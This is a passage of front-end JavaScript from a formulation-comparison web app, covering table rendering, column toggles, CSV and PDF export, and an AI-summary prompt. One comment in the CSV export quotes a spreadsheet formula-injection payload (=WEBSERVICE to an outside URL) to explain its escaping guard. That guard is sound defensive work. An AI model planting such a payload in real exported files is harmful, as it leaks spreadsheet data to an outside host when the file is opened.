          const firstRaws = cols.map(c => getRawVal(sortedForms[0],c));
          if (fi > 0 && raws.every((r,i) => r === firstRaws[i])) return '';
        }
        const cells = cols.map((c,i) => `<td class="${colDiff[i] ? 'fc-dcol' : ''}" style="padding:6px 10px;${BS};font-size:12.5px">${getCellVal(f,c)}</td>`).join('');
        return `<tr class="fc-row${fi % 2 ? ' fc-band' : ''}">
          <td style="padding:6px 10px;${BS};font-weight:600;font-size:12.5px;white-space:nowrap" title="${esc(f.name)}${f.version?' v'+esc(f.version):''}">
            <a class="fc-head-link" style="cursor:pointer" onclick="navigate('formulation-detail',${fdParams(f.id,'composition')})">${esc(f.name)}</a>
            ${f.version?`<span style="font-size:10.5px;color:var(--dk-muted, #64748b);font-weight:400;margin-left:4px">v${esc(f.version)}</span>`:''}
          </td>${cells}
        </tr>`;
      }).join('')}
    </tbody>
  </table>`;
}

// ---- Compare toolbar actions ----
function _compareColPickerHtml(forms) {
  if (!_fCompareColPickerOpen) return '';
  const allIngIds  = [...new Set(forms.flatMap(f => (f.composition||[]).map(c => c.ingredientId)))].filter(Boolean);
  const allIngs    = _faIngBySize(forms, allIngIds.map(id => db.ingredients.find(i => i.id === id)).filter(Boolean));
  const allCfNames = [...new Set(forms.flatMap(f => (f.customFields||[]).map(cf => cf.name)))];
  const generalCols = ['ID','Status','Type','Project','Ingredients','Steps','Samples','Batches',...((typeof flCostHidden === 'function' && flCostHidden()) ? [] : ['Cost / kg'])];

  const colGroup = (label, cols) => {
    if (!cols.length) return '';
    const encodedCols = encodeURIComponent(JSON.stringify(cols));
    return `<div style="margin-bottom:12px">
      <div style="display:flex;align-items:center;gap:8px;margin-bottom:6px">
        <span style="font-size:11px;font-weight:700;text-transform:uppercase;letter-spacing:.5px;color:var(--text-muted)">${label}</span>
        <button class="btn btn-secondary btn-sm btn-mini" style="padding:1px 7px;font-size:11px" onclick="compareSelectGroupCols('${encodedCols}',true)">${flMsg('ui.common.all', null, "All")}</button>
        <button class="btn btn-secondary btn-sm btn-mini" style="padding:1px 7px;font-size:11px" onclick="compareSelectGroupCols('${encodedCols}',false)">${flMsg('ui.common.none', null, "None")}</button>
      </div>
      <div style="display:flex;flex-wrap:wrap;gap:5px">
        ${cols.map(c => {
          const visible = !_fCompareHiddenCols.has(c);
          const safeC = esc(c).replace(/"/g, '&quot;');
          return `<label style="display:flex;align-items:center;gap:4px;padding:3px 10px;border:1px solid ${visible?'var(--primary)':'var(--border)'};border-radius:12px;cursor:pointer;font-size:12px;background:${visible?'var(--dk-blue-bg, #eff6ff)':'var(--dk-surface, #fff)'};user-select:none;transition:all .15s">
            <input type="checkbox" ${visible?'checked':''} onchange="toggleCompareCol(this.dataset.col,this.checked)" data-col="${safeC}" style="accent-color:var(--primary)" />
            ${esc(c)}
          </label>`;
        }).join('')}
      </div>
    </div>`;
  };

  return `<div style="padding:12px 18px;border-bottom:1px solid var(--border);background:var(--dk-subtle, #fafafa)">
    <div style="display:flex;align-items:center;gap:8px;margin-bottom:10px">
      <span style="font-size:13px;font-weight:600;color:var(--text)">${flMsg('ui.fma.visible_cols', null, "Visible Columns")}</span>
      <button class="btn btn-secondary btn-sm" onclick="compareSelectAllCols(true)">${flMsg('ui.fma.show_all', null, "Show All")}</button>
      <button class="btn btn-secondary btn-sm" onclick="compareSelectAllCols(false)">${flMsg('ui.fma.hide_all', null, "Hide All")}</button>
    </div>
    ${colGroup(flMsg('ui.fma.sec_general', null, "General"), generalCols)}
    ${colGroup(flMsg('ui.rpt.sec_composition', null, "Composition"), allIngs.map(i => i.name))}
    ${colGroup(flMsg('ui.proj.custom_fields', null, "Custom Fields"), allCfNames)}
    ${colGroup(flMsg('ui.bat.params_tab', null, "Params"), _faTheoTable(forms).names)}
    ${colGroup(flMsg('ui.nl.tab.label', null, "Label"), _faLabelTable(forms).names)}
    ${colGroup(flMsg('ui.col.process', null, "Process"), _FPROC_COLS)}
  </div>`;
}

function compareToggleColPicker() {
  _fCompareColPickerOpen = !_fCompareColPickerOpen;
  _renderAnalysisTab('compare');
}

function toggleCompareCol(name, visible) {
  if (visible) _fCompareHiddenCols.delete(name);
  else _fCompareHiddenCols.add(name);
  _persistCompareLayout();
  // Re-render just the table (skip the full tab re-render to keep the
  // checkbox-focus state intact), then re-mount the viz so the plot's
  // param list reflects the new visibility. Without the re-mount the
  // chart kept showing all original params even after the user hid
  // columns in the table — bug surfaced by user testing.
  const forms = _fCompareIds.map(id => db.formulations.find(f => f.id === id)).filter(Boolean);
  const wrap = document.getElementById('compare-table-wrap');
  if (wrap) { wrap.innerHTML = _fCompareTransposed ? _compareTableTransposed(forms) : _compareTableNormal(forms); _applyCompareResize(); }
  _fCompareMountViz();
}

function compareSelectAllCols(allVisible) {
  const forms = _fCompareIds.map(id => db.formulations.find(f => f.id === id)).filter(Boolean);
  const allIngIds  = [...new Set(forms.flatMap(f => (f.composition||[]).map(c => c.ingredientId)))].filter(Boolean);
  const allIngs    = allIngIds.map(id => db.ingredients.find(i => i.id === id)).filter(Boolean);
  const allCfNames = [...new Set(forms.flatMap(f => (f.customFields||[]).map(cf => cf.name)))];
  const allCols    = ['ID','Status','Type','Project','Ingredients','Steps','Samples','Batches',...((typeof flCostHidden === 'function' && flCostHidden()) ? [] : ['Cost / kg']), ..._FPROC_COLS, ...allCfNames, ..._faTheoTable(forms).names, ..._faLabelTable(forms).names, ...allIngs.map(i => i.name)];
  if (allVisible) _fCompareHiddenCols.clear();
  else allCols.forEach(c => _fCompareHiddenCols.add(c));
  _persistCompareLayout();
  _renderAnalysisTab('compare');
}

function compareSelectGroupCols(encodedCols, allVisible) {
  const cols = JSON.parse(decodeURIComponent(encodedCols));
  if (allVisible) cols.forEach(c => _fCompareHiddenCols.delete(c));
  else cols.forEach(c => _fCompareHiddenCols.add(c));
  _persistCompareLayout();
  _renderAnalysisTab('compare');
}

function compareTogglePillsCollapsed() {
  _fComparePillsCollapsed = !_fComparePillsCollapsed;
  try { localStorage.setItem('formlab_fa_pills_collapsed', _fComparePillsCollapsed ? '1' : '0'); } catch {}
  _renderAnalysisTab('compare');
}

function compareToggleTranspose() {
  _fCompareTransposed = !_fCompareTransposed;
  _fCompareSortCol = ''; _fCompareSortDir = 'asc'; // reset sort + widths + col order when flipping orientation
  _fCompareColWidths = {};
  _fCompareColOrder  = [];
  _persistCompareLayout();   // persist the reset so it survives a reload too
  _renderAnalysisTab('compare');
}

function compareSort(col) {
  // A column resize just ended: the trailing click can land on the th body
  // (not the resize handle) when the drag moved the pointer off the handle —
  // e.g. dragging the first column LEFT past its min width — so the handle's
  // own stopPropagation misses it. Swallow the sort that would follow.
  if (window._colResizeJustEnded && (Date.now() - window._colResizeJustEnded) < 400) {
    window._colResizeJustEnded = 0; return;
  }
  if (_fCompareSortCol === col) {
    _fCompareSortDir = _fCompareSortDir === 'asc' ? 'desc' : 'asc';
  } else {
    _fCompareSortCol = col;
    _fCompareSortDir = 'asc';
  }
  const forms = _fCompareIds.map(id => db.formulations.find(f => f.id === id)).filter(Boolean);
  const wrap = document.getElementById('compare-table-wrap');
  if (wrap) { wrap.innerHTML = _fCompareTransposed ? _compareTableTransposed(forms) : _compareTableNormal(forms); _applyCompareResize(); }
}
function compareToggleDiffOnly() {
  _fCompareDiffOnly = !_fCompareDiffOnly;
  _renderAnalysisTab('compare');
}
function compareToggleOriginOnly() {
  _fCompareOriginOnly = !_fCompareOriginOnly;
  _renderAnalysisTab('compare');
}
// Toggle the ingredient-value display mode between absolute (raw
// c.amount + unit, top-level rows) and percent (effective wt-%, with
// sub-formula flattening). Shared between the Compare composition
// rows and the Ingredient Map stats — re-render the active tab so
// either view picks it up. State is persisted across sessions.
function _analysisToggleIngValueMode() {
  _fAnalysisIngValueMode = (_fAnalysisIngValueMode === 'pct') ? 'abs' : 'pct';
  try { localStorage.setItem('formlab_fa_ing_val_mode', _fAnalysisIngValueMode); } catch {}
  // Re-render whichever Analysis tab is currently active. Both
  // Compare and Ingredient Map honor the flag, so just refresh.
  if (typeof _renderAnalysisTab === 'function' && typeof _fAnalysisTab !== 'undefined') {
    _renderAnalysisTab(_fAnalysisTab);
  }
}
// Compare redraws when the app-wide colour-blind choice changes while it is open.
if (typeof window !== 'undefined') window.addEventListener('fl-cbchange', () => {
  if (typeof currentView === 'string' && currentView === 'formulations' && typeof _fAnalysisOpen !== 'undefined' && _fAnalysisOpen && typeof _fAnalysisTab !== 'undefined') _renderAnalysisTab(_fAnalysisTab);
});
// Section chips (multi-select). Order = display order in the toolbar and
// in the comparison table.
// Canonical section order — used for the chips AND the table/CSV/PDF render
// order so they all agree: what it IS (general, composition, custom) then how
// it's MADE (process metrics, then the step-by-step procedure).
const _FCMP_SECTIONS = [
  ['general', flMsg('ui.fma.sec_general', null, "General")], ['composition', flMsg('ui.rpt.sec_composition', null, "Composition")], ['custom', flMsg('ui.proj.custom_fields', null, "Custom Fields")], ['params', flMsg('ui.bat.params_tab', null, "Params")], ['label', flMsg('ui.nl.tab.label', null, "Label")],
  ['process', flMsg('ui.col.process', null, "Process")], ['procedure', flMsg('ui.ingex.procedure', null, "Procedure")], ['tests', flMsg('ui.fma.sec_tests', null, "Test Results")],
];
// Toggle one section on/off; never let the last one turn off (nothing to show).
function compareToggleSection(key) {
  if (_fCompareSections.has(key)) { if (_fCompareSections.size > 1) _fCompareSections.delete(key); }
  else _fCompareSections.add(key);
  _renderAnalysisTab('compare');
}
function compareAllSections() {
  _fCompareSections = new Set(_FCMP_SECTIONS.map(s => s[0]));
  _renderAnalysisTab('compare');
}
function compareSetIngSearch(val) {
  _fCompareIngSearch = val;
  // Re-render ONLY the table, not the whole tab — re-rendering analysis-content
  // would recreate this <input> mid-keystroke and steal focus. The toolbar (and
  // the focused filter field) stay put; same pattern as compareSort.
  const forms = _fCompareIds.map(id => db.formulations.find(f => f.id === id)).filter(Boolean);
  const wrap = document.getElementById('compare-table-wrap');
  if (wrap) { wrap.innerHTML = _fCompareTransposed ? _compareTableTransposed(forms) : _compareTableNormal(forms); _applyCompareResize(); }
}

function toggleCompareFormula(id, el) {
  if (_fCompareIds.includes(id)) _fCompareIds = _fCompareIds.filter(x => x !== id);
  else _fCompareIds.push(id);
  _persistLastCompareIds();
  // Each pick redraws the whole tab and moves the ticked chip to the front (picks
  // sort first), so the list under the pointer jumped 700–900 px (36e). Keep its
  // NEIGHBOUR where it was: the chips you are reading through stay put.
  const chip = el && el.closest('.cmp-chip');
  const nb = chip && (chip.nextElementSibling || chip.previousElementSibling);
  const nbInput = nb && nb.querySelector('input[data-fid]');
  const nbId = nbInput ? nbInput.getAttribute('data-fid') : '';
  const refind = () => nbId ? [...document.querySelectorAll('.cmp-chip input[data-fid]')].find(x => x.getAttribute('data-fid') === nbId) : null;
  if (typeof flKeepClickedInPlace === 'function') flKeepClickedInPlace(nbInput, refind, () => _renderAnalysisTab('compare'));
  else _renderAnalysisTab('compare');
}

// Persist the latest compare picks so a returning user can restore
// them from the empty state without re-finding every formula in the
// pills. Only saved when ≥ 2 are selected (the same threshold the
// Compare view needs to render anything useful).
function _persistLastCompareIds() {
  try {
    if (_fCompareIds.length >= 2) {
      localStorage.setItem('formlab_fa_last_compare_ids', JSON.stringify(_fCompareIds));
    }
  } catch {}
}

function _readLastCompareIds() {
  try {
    const raw = localStorage.getItem('formlab_fa_last_compare_ids');
    const parsed = JSON.parse(raw || '[]');
    if (!Array.isArray(parsed)) return [];
    // Filter out any ids that no longer exist (the user may have
    // deleted those formulations since the last save).
    return parsed.filter(id => db.formulations.some(f => f.id === id));
  } catch { return []; }
}

// Restore the previously-compared set into the current picks. Called
// from the empty state's "Last comparison" hint.
function compareRestoreLast() {
  const ids = _readLastCompareIds();
  if (ids.length < 2) return;
  _fCompareIds = ids;
  _renderAnalysisTab('compare');
}

// ---- Export: full compare table CSV ----
function exportCompareCSV() {
  if (typeof flExportAllowed === 'function' && !flExportAllowed('bulk', 'a CSV of a formula comparison', { records: _faExportRecs('compare'), format: 'CSV' })) return;   // what members can take out (0114); EX1
  const forms = _fCompareIds.map(id => db.formulations.find(f => f.id === id)).filter(Boolean);
  if (forms.length < 2) return;

  // Mirror the on-screen table: pct mode surfaces nested-formula leaves.
  const allIngIds      = _faCompareIngIds(forms);
  const allIngs        = _faIngBySize(forms, allIngIds.map(id => db.ingredients.find(i => i.id === id)).filter(Boolean));
  const allCfNames     = [...new Set(forms.flatMap(f => (f.customFields||[]).map(cf => cf.name)))];
  const ingSearchLower = _fCompareIngSearch.toLowerCase();
  const showGeneral    = _fCompareSections.has('general');
  const showComposition= _fCompareSections.has('composition');
  const showCustom     = _fCompareSections.has('custom');

  // Use the shared csvCell helper — RFC 4180 quoting PLUS the formula-injection
  // guard. Quoting alone does not protect: Excel strips the quotes and then
  // evaluates, so a name of =WEBSERVICE("http://x/?d="&A1) exfiltrates the
  // neighbouring row the moment the file is opened. Fallback mirrors csvCell for
  // the case where utils.js has not loaded.
  const q = (typeof csvCell === 'function') ? csvCell : (v => { let t = String(v == null ? '' : v); if (/^[=+\-@\t\r\n]/.test(t)) t = "'" + t; return /[",\n\r]/.test(t) ? '"' + t.replace(/"/g, '""') + '"' : t; });

  // Resolve a plain-text value for any column name
  const getVal = (f, col) => {
    if (col==='ID')          return f.uid||'';
    if (col==='Status')      return f.status||'';
    if (col==='Type')        return f.type||'';
    if (col==='Project')     return db.projects.find(p=>p.id===f.projectId)?.name||'';
    if (col==='Ingredients') return String((f.composition||[]).length);
    if (col==='Cost / kg')   { try { const _c=(typeof computeFormulationCost==='function')?computeFormulationCost(f):null; return (_c&&isFinite(_c.perKg)&&!_c.nonePriced)?String(_c.perKg):''; } catch(_){ return ''; } }
    if (col==='Steps')       return String((f.steps||[]).length);
    if (col==='Samples')     return String(_compareSampleCount(f.id));
    if (col==='Batches')     return String(_compareBatchCount(f.id));
    if (_FPROC_COLS.includes(col)) return _fProcCell(col, _fProcessMetrics(f)).r;
    const cf = (f.customFields||[]).find(c=>c.name===col);
    if (cf) return cf.value||'';
    const ing = allIngs.find(i=>i.name===col);
    if (ing) {
      if (_faPctFor(f)) {
        const v = _faEffectiveIngPctMap(f).get(ing.id);
        return (v !== undefined && v !== null) ? String(v) : '';
      }
      const c=(f.composition||[]).find(c=>c.ingredientId===ing.id);
      // As-entered amounts can mix units across formulas (g vs %), so each cell keeps its unit.
      return c ? `${c.amount}${c.unit ? ' ' + c.unit : ''}` : '';
    }
    if (_theoSet.has(col)) return _theo.cell(f, col).r;
    if (_labSet.has(col)) return _lab.cell(f, col).r;
    if (testSet.has(col)) return _faTestCellText(_testMapOf(f), col);
    return '';
  };

  // Build visible column list — same logic as the table renderers
  const showParams     = _fCompareSections.has('params');
  const _theo          = showParams ? _faTheoTable(forms) : { names: [], cell: () => ({ d: '', r: '' }) };
  const _theoSet       = new Set(_theo.names);
  const showLabel      = _fCompareSections.has('label');
  const _lab           = showLabel ? _faLabelTable(forms) : { names: [], cell: () => ({ d: '', r: '' }) };
  const _labSet        = new Set(_lab.names);
  const showProcess    = _fCompareSections.has('process');
  const showTests      = _fCompareSections.has('tests');
  const _tt            = showTests ? _faTestTable(forms) : null;
  const testNames      = showTests ? _tt.names : [];
  const testSet        = new Set(testNames);
  const _testMapOf     = f => _tt ? _tt.mapOf(f) : new Map();
  const visibleCols = [...new Set([
    ...(showGeneral     ? ['ID','Status','Type','Project','Ingredients','Steps','Samples','Batches',...((typeof flCostHidden === 'function' && flCostHidden()) ? [] : ['Cost / kg'])].filter(c => !_fCompareHiddenCols.has(c)) : []),
    ...(showComposition ? allIngs.filter(i => !_fCompareHiddenCols.has(i.name) && (!ingSearchLower || i.name.toLowerCase().includes(ingSearchLower))).map(i=>i.name) : []),
    ...(showCustom      ? allCfNames.filter(c => !_fCompareHiddenCols.has(c)) : []),
    ...(showParams      ? _theo.names.filter(c => !_fCompareHiddenCols.has(c)) : []),
    ...(showLabel       ? _lab.names.filter(c => !_fCompareHiddenCols.has(c)) : []),
    ...(showProcess     ? _FPROC_COLS.filter(c => !_fCompareHiddenCols.has(c)) : []),
    ...(showTests       ? testNames.filter(c => !_fCompareHiddenCols.has(c)) : []),
  ])];

  const colDiffers = col => new Set(forms.map(f => getVal(f, col))).size > 1;
  // Header text for a column: wt% on composition columns in % mode, the
  // currency on Cost / kg (the cells are bare numbers).
  const ingNames = new Set(allIngs.map(i => i.name));
  const costCcy = (() => { for (const f of forms) { try { const c = (typeof computeFormulationCost === 'function') ? computeFormulationCost(f) : null; if (c && c.currency) return c.currency; } catch (_) {} } return ''; })();
  const hdr = col => (col === 'Cost / kg' && costCcy) ? `Cost / kg (${costCcy})`
    : (ingNames.has(col) && _fAnalysisIngValueMode === 'pct' && !forms.some(_faNoPct)) ? `${col} (wt%)` : col;

  const rows = [];

  if (_fCompareTransposed) {
    // Formulas as rows — match the transposed table view
    const cols = _fCompareDiffOnly ? visibleCols.filter(colDiffers) : visibleCols;
    rows.push(['Formula', ...cols.map(hdr)].map(q).join(','));
    forms.forEach((f, fi) => {
      if (_fCompareDiffOnly && fi > 0) {
        const same = cols.every(c => getVal(f,c) === getVal(forms[0],c));
        if (same) return;
      }
      rows.push([f.name, ...cols.map(c => getVal(f,c))].map(q).join(','));
    });
  } else {
    // Fields as rows — match the normal table view
    rows.push(['Field', ...forms.map(f => f.name+(f.version?' v'+f.version:''))].map(q).join(','));
    visibleCols.forEach(col => {
      const vals = forms.map(f => getVal(f,col));
      if (_fCompareDiffOnly && new Set(vals).size <= 1) return;
      rows.push([hdr(col), ...vals].map(q).join(','));
    });
  }

  // UTF-8 BOM so Excel (esp. macOS) reads non-ASCII glyphs correctly; CRLF per RFC 4180.
  const blob = new Blob(['﻿' + flTakeCsvMark() + rows.join('\r\n')], { type:'text/csv;charset=utf-8;' });
  const a = document.createElement('a'); a.href = URL.createObjectURL(blob);
  a.download = `formula-compare-${flTodayIso()}.csv`; a.click();
}

// ---- Branded PDF report of the comparison ----
// Opens a print-ready, branded document (logo + title + meta + a grid table of
// General / Composition / Theoretical-parameter rows × the compared formulas)
// in a new window and auto-triggers print, so the user can "Save as PDF".
// Reuses the shared print stylesheet (_FMPRINT_CSS) + helpers from
// formulations-print.js for a look consistent with the other TTLab reports.
function _openComparePrintWindow() {
  if (typeof flExportAllowed === 'function' && !flExportAllowed('bulk', 'a PDF of a formula comparison', { records: _faExportRecs('compare'), format: 'PDF' })) return;   // what members can take out (0114); EX1
  if (typeof hasFeature === 'function' && !hasFeature('export.brandedReport')) { if (typeof proUpsell === 'function') proUpsell('export.brandedReport'); return; }
  const forms = _fCompareIds.map(id => db.formulations.find(f => f.id === id)).filter(Boolean);
  if (forms.length < 2) { if (typeof toast === 'function') toast((globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.views.formulations-analyze.message.toast.3ef9df7e02", { defaultValue: "Pick at least 2 formulas to export a report." }) : ('Pick at least 2 formulas to export a report.'))); return; }

  const esc2 = (typeof esc === 'function') ? esc : (s => String(s == null ? '' : s));
  const num  = (typeof _fmpNum === 'function') ? _fmpNum : (n => String(n));
  const pctMode = _fAnalysisIngValueMode === 'pct';

  const headCells = `<th style="text-align:left">${flMsg('ui.docext.col_field', null, "Field")}</th>` +
    forms.map(f => `<th>${esc2(f.name)}${f.version ? `<div style="font-weight:400;font-size:10px;opacity:.75">v${esc2(f.version)}</div>` : ''}</th>`).join('');
  const row = (label, vals) => `<tr><th style="text-align:left;white-space:nowrap">${esc2(label)}</th>${vals.map(v => `<td style="text-align:center">${v}</td>`).join('')}</tr>`;
  const section = (title, body) => body ? `<tr><td colspan="${forms.length + 1}" class="cmp-sec">${esc2(title)}</td></tr>${body}` : '';

  // General
  const projName = f => db.projects.find(p => p.id === f.projectId)?.name || '—';
  const costPerKg = f => {
    try { const c = (typeof computeFormulationCost === 'function') ? computeFormulationCost(f) : null; return (c && isFinite(c.perKg) && !c.nonePriced) ? num(+c.perKg.toFixed(2)) : '—'; }
    catch (_) { return '—'; }
  };
  const genBody = [
    row(flMsg('ui.col.id', null, "ID"), forms.map(f => esc2(f.uid || '—'))),
    row(flMsg('ui.col.status', null, "Status"), forms.map(f => esc2(f.status || '—'))),
    row(flMsg('ui.col.type', null, "Type"), forms.map(f => esc2(f.type || '—'))),
    row(flMsg('ui.col.project', null, "Project"), forms.map(f => esc2(projName(f)))),
    row(flMsg('ui.col.ingredients', null, "Ingredients"), forms.map(f => String((f.composition || []).length))),
    ...((typeof flCostHidden === 'function' && flCostHidden()) ? [] : [row(flMsg('ui.col.cost_per_kg', null, "Cost / kg"), forms.map(f => costPerKg(f)))]),   // 0267
  ].join('');

  // Process metrics + aligned procedure steps (plain text for print).
  const _procM = forms.map(_fProcessMetrics);
  const _procCellTxt = (col, m) => {
    switch (col) {
      case 'Total time (min)': return m.totalTime == null ? '—' : `${_fNum(m.totalTime)} min`;
      case 'Max temp (°C)':    return m.maxTemp   == null ? '—' : `${_fNum(m.maxTemp)} °C`;
      case 'Max shear (rpm)':  return m.maxRpm    == null ? '—' : `${_fNum(m.maxRpm)} rpm`;
      case 'Add-points':       return String(m.addPoints);
      case 'Equipment':        return m.equipCount ? esc2(m.equipNames.join(', ')) : '—';
    }
    return '—';
  };
  const processBody = _FPROC_COLS.map(col => row(col, _procM.map(m => _procCellTxt(col, m)))).join('');
  const _maxSteps = Math.max(0, ...forms.map(f => (f.steps || []).length));
  let procedureBody = '';
  for (let i = 0; i < _maxSteps; i++) {
    procedureBody += row(flMsg('ui.fma.step_n', { n: i + 1 }, "Step {{n}}"), forms.map(f => {
      const st = (f.steps || [])[i];
      if (!st) return '—';
      const cond = [];
      if (st.duration != null && st.duration !== '')       cond.push(esc2(st.duration) + ' min');
      if (st.temperature != null && st.temperature !== '') cond.push(esc2(st.temperature) + ' °C');
      if (st.rpm != null && st.rpm !== '')                 cond.push(esc2(st.rpm) + ' rpm');
      const eq = _fStepEquipNames(st); if (eq.length) cond.push(esc2(eq.join(', ')));
      const adds = _fStepAddNames(st);
      return esc2(st.description || '—') + (cond.length ? ` <span style="opacity:.55">(${cond.join(' · ')})</span>` : '') + (adds.length ? ` <span style="color:var(--dk-blue-fg, #2563eb)">[+ ${esc2(adds.join(', '))}]</span>` : '');
    }));
  }

  // Composition (respects the % / Abs toggle)
  const allIngIds = _faCompareIngIds(forms);
  const allIngs = _faIngBySize(forms, allIngIds.map(id => db.ingredients.find(i => i.id === id)).filter(Boolean));

  const compVal = (f, ing) => {
    if (pctMode && !_faNoPct(f)) { const v = _faEffectiveIngPctMap(f).get(ing.id); return (v != null) ? `${num(+(+v).toFixed(2))} <span style="opacity:.55">wt%</span>` : '—'; }
    const c = (f.composition || []).find(c => c.ingredientId === ing.id);
    return c ? `${esc2(c.amount)} <span style="opacity:.55">${esc2(c.unit || 'wt%')}</span>` : '—';
  };
  const compBody = allIngs.map(ing => row(ing.name, forms.map(f => compVal(f, ing)))).join('');

  // Theoretical parameters (evaluated per formula; cross-refs resolve)
  let theoBody = '';
  if (typeof _tpEffectiveParams === 'function' && typeof _tpEvaluateAll === 'function' && typeof _tpBuildRows === 'function') {
    const names = [], seen = new Set();
    const perForm = forms.map(f => {
      const params = _tpEffectiveParams('formulation', f);
      params.forEach(p => { const k = String(p.name || '').trim().toLowerCase(); if (p.name && !seen.has(k)) { seen.add(k); names.push({ name: p.name, unit: p.unit || '' }); } });
      const compRows = (_tpEffectiveComposition('formulation', f).rows) || [];
      const res = _tpEvaluateAll(params, _tpBuildRows(compRows));
      const m = {};
      params.forEach(p => { if (!p.name) return; const r = res[p.id]; m[String(p.name).trim().toLowerCase()] = r; });
      return m;
    });
    if (names.length) {
      theoBody = names.map(n => row(n.name + (n.unit ? ` (${esc2(n.unit)})` : ''), perForm.map(m => {
        const r = m[n.name.toLowerCase()];
        if (!r) return '—';
        if (r.error) return '<span style="color:var(--dk-red-fg, #b91c1c)">ERR</span>';
        return Number.isFinite(r.value) ? num(+r.value.toFixed(3)) : '—';
      }))).join('');
    }
  }

  // The print follows the Sections chips, like the screen and the CSV (62p). It used to print every section.
  const on = k => _fCompareSections.has(k);
  const labelBody = (() => { const lt = _faLabelTable(forms); return lt.names.map(n => row(n, forms.map(f => lt.cell(f, n).d))).join(''); })();

  // Test results — latest reading per parameter, with a pass/fail mark vs spec.
  // ✓/✗ glyphs (not just colour) keep it legible when the PDF is printed B/W.
  let testBody = '';
  {
    const tt = _faTestTable(forms);
    const tMaps = forms.map(f => tt.mapOf(f));
    testBody = tt.names.map(name => row(esc2(name), tMaps.map(pm => {
      const c = pm.get(name);
      if (!c) return '—';
      const mark = c.pf === 'pass' ? ' <span style="color:var(--dk-green-fg, #16a34a)">✓</span>'
                 : c.pf === 'fail' ? ' <span style="color:var(--dk-red-fg, #dc2626)">✗</span>' : '';
      const red = c.reduced ? ` <span style="opacity:.55">(${esc2(c.redLabel)})</span>` : '';
      return `${esc2(_faTestCellText(pm, name))}${esc2(_faTestSdText(c))}${red}${mark}`;
    }))).join('');
  }

  const projects = [...new Set(forms.map(projName).filter(p => p && p !== '—'))];
  const meta = [
    [flMsg('ui.col.formulas', null, "Formulas"), String(forms.length)],
    [flMsg('ui.dash.fold.projects', null, "Projects"), projects.length ? esc2(projects.join(', ')) : '—'],
    [flMsg('ui.fma.comp_basis', null, "Composition basis"), pctMode ? flMsg('ui.fma.basis_pct', null, "Effective wt-% (sub-formulas flattened)") : flMsg('ui.fma.basis_abs', null, "As entered (top-level rows)")],
    [flMsg('ui.rpt.col_generated', null, "Generated"), esc2(new Date().toLocaleString())],
  ];
  // The shared report shell (18w): the same header, fonts, black and white, and preview as every other report.
  const facts = meta.filter(([k]) => k !== flMsg('ui.rpt.col_generated', null, "Generated"));
  const html = `<!DOCTYPE html><html><head><meta charset="utf-8">
    <title>Comparison Report: Formulas</title>
    <style>${_REPORT_CSS}${typeof flPrintPageCss === 'function' ? flPrintPageCss() : ''}${forms.length > 4 ? '@page{size:landscape}' : ''}
      .cmp-grid { width:100%; border-collapse:collapse; font-size:11px; }
      .cmp-grid th, .cmp-grid td { border:1px solid #999; padding:4px 7px; }
      .cmp-grid thead th { border-bottom:1px solid #111; font-weight:600; vertical-align:bottom; }
      .cmp-grid tbody th { font-weight:600; }
      .cmp-grid td.cmp-sec { font-weight:600; font-size:12px; padding-top:10px; border-left:0; border-right:0; border-bottom:1px solid #111; }
      /* TTLab style: a light header band, soft row lines, no grid. */
      body.rpt-round .cmp-grid th, body.rpt-round .cmp-grid td { border:0; border-bottom:1px solid #eceef1; }
      body.rpt-round .cmp-grid thead th { background:#f3f4f6; border-bottom:0; }
      body.rpt-round .cmp-grid thead th:first-child { border-radius:8px 0 0 8px; } body.rpt-round .cmp-grid thead th:last-child { border-radius:0 8px 8px 0; }
      body.rpt-round .cmp-grid td.cmp-sec { border-bottom:1px solid var(--dk-line, #d1d5db); }
    </style></head>
    <body>
      ${_rptHeadHtml(flMsg('ui.tcmp.report_title', null, "Comparison Report"), flMsg('ui.col.formulas', null, "Formulas"))}
      <dl class="facts">${facts.map(([k, v]) => `<dt>${esc2(k)}</dt><dd>${v}</dd>`).join('')}</dl>
      <table class="cmp-grid">
        <thead><tr>${headCells}</tr></thead>
        <tbody>
          ${on('general') ? section(flMsg('ui.fma.sec_general', null, "General"), genBody) : ''}
          ${on('composition') ? section(flMsg('ui.rpt.sec_composition', null, "Composition"), compBody) : ''}
          ${on('params') ? section(flMsg('ui.fma.sec_params_calc', null, "Params (calculated)"), theoBody) : ''}
          ${on('label') ? section(flMsg('ui.fma.sec_label_decl', null, "Label (per serving, as declared)"), labelBody) : ''}
          ${on('process') ? section(flMsg('ui.col.process', null, "Process"), processBody) : ''}
          ${on('procedure') ? section(flMsg('ui.fma.sec_proc_align', null, "Procedure (steps aligned by position)"), procedureBody) : ''}
          ${on('tests') ? section(flMsg('ui.fma.sec_tests_report', null, "Test results (latest reading, ✓ pass / ✗ fail vs spec)"), testBody) : ''}
        </tbody>
      </table>
      <div class="rpt-foot">${_rptFootText()}</div>
    </body></html>`;
  _reportShow('Comparison Report, Formulas', html);
}

// ---- Ask the AI assistant to summarise the comparison ----
// The AI already sees each formula's composition + theoretical parameters via
// buildDbContext, so we only need to name the formulas and the angle we want.
function compareAskAI() {
  if (typeof hasFeature === 'function' && !hasFeature('ai.analysis')) { if (typeof proUpsell === 'function') proUpsell('ai.analysis'); return; }
  const forms = _fCompareIds.map(id => db.formulations.find(f => f.id === id)).filter(Boolean);
  if (forms.length < 2) { if (typeof toast === 'function') toast((globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.views.formulations-analyze.message.toast.37f24be9de", { defaultValue: "Pick at least 2 formulas to ask AI." }) : ('Pick at least 2 formulas to ask AI.'))); return; }
  if (typeof getGeminiKey === 'function' && !getGeminiKey()) {
    if (typeof promptGeminiKey === 'function') promptGeminiKey();
    else if (typeof toast === 'function') toast(flMsg('ui.doegen.ai_key_first', null, "Set an AI key first. Open the AI assistant and click the settings icon."));
    return;
  }
  const list = forms.map(f => `${f.name}${f.version ? ` v${f.version}` : ''}${f.uid ? ` [${f.uid}]` : ''}`).join(', ');
  const prompt = `Compare these formulas and summarize the key differences in composition, cost, and theoretical parameters: ${list}. ` +
    `Call out which ingredients differ most, any cost/performance trade-offs, and which formula best fits common goals (e.g. lowest cost, highest actives, best balance). Look each formula up by its UID for the figures rather than guessing, and keep it concise.`;
  if (typeof openAiDrawer === 'function') openAiDrawer();
  requestAnimationFrame(() => requestAnimationFrame(() => {
    const inp = document.getElementById('gemini-input');
    if (!inp) { if (typeof toast === 'function') toast(flMsg('ui.doegen.ai_unavailable', null, "AI assistant unavailable.")); return; }
    inp.value = prompt;
